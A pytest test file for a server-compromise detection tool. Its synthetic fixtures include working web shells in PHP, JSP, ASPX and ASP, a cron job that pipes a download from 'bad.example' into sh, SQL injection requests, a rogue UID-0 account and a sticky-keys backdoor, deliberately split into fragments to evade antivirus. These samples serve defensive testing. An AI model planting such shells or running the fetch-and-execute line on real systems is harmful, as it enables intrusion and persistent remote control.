"""Hacked server check. The attack samples are put together from pieces, so that antivirus programs leave this file alone."""
import gzip, io, tarfile, zipfile
from datetime import datetime, timezone
from pathlib import Path

import pytest
from cti import hostcheck
from cti.hostcheck import FIX, TEXT, Check, letter, say

NOW = 1_797_900_000
DAY = 86400
EV, POST = "ev" + "al", "$_PO" + "ST"
SHELL = f"<?php @{EV}({POST}['k']); ?>"


def web(t, ip, method, url, status, size, ua="Mozilla/5.0"):
    return f'{ip} - - [{datetime.fromtimestamp(t, timezone.utc):%d/%b/%Y:%H:%M:%S} +0000] "{method} {url} HTTP/1.1" {status} {size} "-" "{ua}"'


def ssh(t, msg, prog="sshd[9]"):
    return f"{datetime.fromtimestamp(t, timezone.utc):%b %e %H:%M:%S} web1 {prog}: {msg}"


def pack(files):
    f = io.BytesIO()
    with tarfile.open(fileobj=f, mode="w:gz") as t:
        for name, body in files:
            i = tarfile.TarInfo(name); i.size, i.mtime = len(body := body.encode()), NOW - 2 * DAY
            t.addfile(i, io.BytesIO(body))
    f.seek(0)
    return f


def report(kind="linux", **parts):
    parts = {"meta": f"host=web1\nos=Test\nnow={NOW}\ntz=+0000\nuid=0\ndays=30", **parts}
    return f"#CTI-CHECK 1 {kind}\n" + "\n".join(f"### {k}\n{v}" for k, v in parts.items()) + "\n"


def check(files, known=None):
    c = Check(); c.read(pack(files))
    return c.finish(known)


def keys(r, level=None):
    return {f["key"] for f in r["findings"] if level in (None, f["level"])}


def story():
    a, t = "5.5.5.5", NOW - 3 * DAY
    log = [web(t + i, a, "GET", "/n.php?id=1%27%20UNION%20SELECT%201,2--", 200, 3000 + i, "sqlmap/1.8") for i in range(40)]
    log += [web(t + 100, a, "GET", "/backup.sql", 200, 5_000_000)] + [web(t + 200 + i, a, "POST", "/admin/login.php", 200, 900) for i in range(60)] + [web(t + 270, a, "POST", "/admin/login.php", 302, 0)]
    log += [web(t + 400 + i, a, "POST", "/uploads/a.php", 200, 50) for i in range(5)] + [web(t + 500 + i, f"9.9.{i}.1", "GET", "/", 200, 1000) for i in range(200)]
    auth = [ssh(t + 600 + i, f"Failed password for deploy from {a} port 1 ssh2") for i in range(30)] + [ssh(t + 700, f"Accepted password for deploy from {a} port 1 ssh2"), ssh(t + 750, "new user: name=sysupd, UID=0, GID=0", "useradd[1]")]
    rep = report(users="root:x:0:0:r:/root:/bin/bash\nsysupd:x:0:0::/root:/bin/bash", cron=f"{t + 800}|/etc/cron.d/x|* * * * * root cu" + "rl -s http://bad.example/a | sh", web=f"{t + 390}|{t}|30|www-data|/var/www/html/uploads/a.php",
                 net="tcp ESTAB 0 0 10.0.0.1:4 6.6.6.6:443")
    return [("report.txt", rep), ("files/var/www/html/uploads/a.php", SHELL), ("logs/access.log", "\n".join(log)), ("logs/auth.log", "\n".join(auth))]


def test_a_break_in_is_put_in_order():
    r = check(story(), {"6.6.6.6": 80})
    assert r["verdict"] == "broken" and {"shell_file", "shell_used", "guess_ok", "uid0", "job", "exposed", "knownip"} <= keys(r, "high") and {"login_ok", "newuser"} <= keys(r, "mid")
    order = [f["key"] for f in r["path"]]
    assert order.index("exposed") < order.index("login_ok") < order.index("shell_file") < order.index("shell_used") < order.index("guess_ok") < order.index("newuser") < order.index("job")
    assert r["attackers"][0]["ip"] == "5.5.5.5" and not any(a["ip"].startswith("9.9.") for a in r["attackers"])
    assert next(f["at"] for f in r["findings"] if f["key"] == "shell_file") == NOW - 3 * DAY + 390        # the server's own time, not the archive's
    for lang in ("en", "ar"):
        t = letter(r, "HOST-1", {"name": "Uni", "name_ar": "جامعة"}, {"name": "CERT", "name_ar": "فريق"}, "amber", lang)
        assert "5.5.5.5" in t and "{x}" not in t
    assert not any(w in t for w in ("attempts", "requests from", "times", "visitor sends"))                # the Arabic letter has no English phrases of ours


def test_a_normal_server_is_quiet():
    log = [web(NOW - DAY + i, f"9.{i % 200}.1.1", "GET", ("/", "/index.php?id=5&order=by-name", "/select-a-course?q=union+hall", "/a.css", "/uploads/cv.pdf")[i % 5], 200, 900 + i) for i in range(2000)]
    rep = report(users="root:x:0:0:r:/root:/bin/bash", cron="1|/etc/cron.d/php|09,39 * * * * root [ -x /usr/lib/php/sessionclean ] && /usr/lib/php/sessionclean", units="1|/lib/systemd/system/nginx.service|ExecStart=/usr/sbin/nginx -g 'daemon on;'",
                 ps="1 0 root 0.0 99 /sbin/init\n20 1 root 0.0 99 nginx: master process /usr/sbin/nginx\n21 20 www-data 0.0 99 nginx: worker process\n30 1 root 0.1 9 /opt/tool --config /dev/shm/tool.json", suid="1|/usr/bin/sudo\n1|/usr/bin/passwd", tmp="1|9|root|/tmp/unpacked/app/bin/run")
    r = check([("report.txt", rep), ("logs/access.log", "\n".join(log)), ("logs/auth.log", ssh(NOW - DAY, "Accepted publickey for ali from 9.9.9.9 port 1 ssh2")), ("files/var/www/index.php", "<?php echo 'hi'; ?>")])
    assert r["verdict"] == "nothing" and not r["findings"] and not r["path"] and [s[0] for s in r["seen"]] == ["ok"] * 4


def test_attacked_but_not_broken():
    r = check([("access.log", "\n".join(web(NOW + i, "5.5.5.5", "GET", "/.env", 404, 100) for i in range(9)) + "\n" + "\n".join(web(NOW + i, "5.5.5.6", "GET", p, 200, 777) for i, p in enumerate(("/.env", "/.git/config", "/x.sql", "/db.zip"))))])
    assert r["verdict"] == "attacked" and "exposed" not in keys(r)      # the site answers every address with the same page
    assert ["no", "auth"] in r["seen"] and "could not check" in letter(r, "H", {}, {}, "amber", "en")


@pytest.mark.parametrize("name,body,key", [
    ("a.php", SHELL, "shell_file"), ("b.php", f"<?php $a=base64_decode('eA==');$a({POST}['x']);", "shell_file"), ("c.php", f"<?php $c={POST}['c'];\nsys" + "tem($c);", "shell_file"),
    ("d.jsp", "<% Run" + "time.getRun" + "time().exec(request.getParameter(\"c\")); %>", "shell_file"), ("e.aspx", '<%@ Page Language="Jscript"%><%' + EV + '(Request.Item["z"],"unsafe");%>', "shell_file"),
    ("f.asp", "<%ex" + 'ecute(request("a"))%>', "shell_file"), ("g.jpg", "\xff\xd8 <?php echo 1;", "shell_maybe"), (".htaccess", "AddType application/x-httpd-php .jpg", "webconf")])
def test_web_shells(name, body, key):
    assert key in keys(check([("files/www/" + name, body)]))


@pytest.mark.parametrize("body", ["<?php /* never use `$_POST['x']` here */ echo htmlspecialchars($_GET['q']);", "<?php $db->exec('DELETE'); $o->system($x); include 'a.php';", "<?php $f = array_map('trim', $_POST['a']);" + " echo 'text of the page';" * 20 + "$data = base64_decode($x);",
                                  "<?php curl_exec($ch); $id = (int) $_GET['id']; preg_replace('/e/', 'a', $x);"])
def test_normal_scripts_are_left_alone(body):
    assert not check([("files/www/n.php", body), ("logs/x.log", "nothing")])["findings"]


def test_windows():
    ev = [f"4625|{NOW + i}|5.5.5.5|Administrator|3|" for i in range(40)] + [f"4624|{NOW + 50}|5.5.5.5|Administrator|10|", f"4720|{NOW + 60}||helpdesk||", f"1102|{NOW + 90}||||", f"7045|{NOW + 70}||updater||C:\\Users\\Public\\u.exe",
          f"4732|{NOW + 61}||Administrators||S-1-5-32-544 S-1-5-21-1"]
    r = check([("report.txt", report("windows", winps="4|0|w3wp.exe|c:\\w3wp.exe|w3wp.exe -ap Default\n9|4|cmd.exe|c:\\cmd.exe|cmd.exe /c whoami", winrun="IFEO|sethc.exe|cmd.exe\nHKLM Winlogon|Shell|explorer.exe\nHKLM Winlogon|Userinit|C:\\Windows\\system32\\userinit.exe,",
                                                    defender="exclusion|0|C:\\Users\\Public", events="\n".join(ev)))])
    assert {"guess_ok", "cleared", "service", "sticky", "webchild"} <= keys(r, "high") and {"newuser", "newadmin", "avoff"} <= keys(r, "mid") and "startup" not in keys(r) and "Remote Desktop" in next(say(f) for f in r["findings"] if f["key"] == "guess_ok")


def test_iis_zip_plain_and_gz():
    iis = "#Software: Microsoft Internet Information Services 10.0\r\n#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status time-taken\r\n" + "\r\n".join(
        f"2026-12-20 10:00:{i:02d} 10.0.0.1 POST /upload/x.aspx - 443 - 5.5.5.5 Mozilla 200 5" for i in range(20))
    z = io.BytesIO()
    with zipfile.ZipFile(z, "w") as a:
        a.writestr("server-check-X\\logs\\C\\inetpub\\u_ex1.log", iis)
    c = Check(); c.read_zip(z); r = c.finish()
    assert r["counts"]["requests"] == 20 and "odd_script" in keys(r)
    line = web(NOW, "5.5.5.5", "GET", "/", 200, 5).encode()
    for raw in (line, gzip.compress(line)):
        c = Check(); c.read(io.BytesIO(raw)); assert c.lines == 1


def test_limits_and_secrets(monkeypatch):
    assert "hunter2" not in hostcheck.clean("mysql password=hunter2 x") and "NOPASSWD: ALL" in hostcheck.clean("a ALL=(ALL) NOPASSWD: ALL")
    monkeypatch.setattr(hostcheck, "LIMIT", 1000)
    with pytest.raises(ValueError):
        Check().read(io.BytesIO(gzip.compress(b"a" * 100_000)))
    assert all(len(v) == 4 and "{x}" in v[2] and "{x}" in v[3] for v in TEXT.values()) and all(len(v) == 2 for v in FIX.values())


def test_scripts_only_read():
    here = Path(hostcheck.__file__).parent / "collect"
    sh, ps = (here / "linux.sh").read_text(), (here / "windows.ps1").read_text()
    assert "/etc/shadow" in sh and 'awk -F: \'$2==""{print $1}\'' in sh          # only names of accounts without a password
    for bad in ("curl -", "wget ", "systemctl ", "kill "):
        assert not any(line.strip().startswith(bad) for line in sh.splitlines())
    for bad in ("Invoke-WebRequest", "Set-ItemProperty", "Stop-Process", "Stop-Service"):
        assert bad not in ps
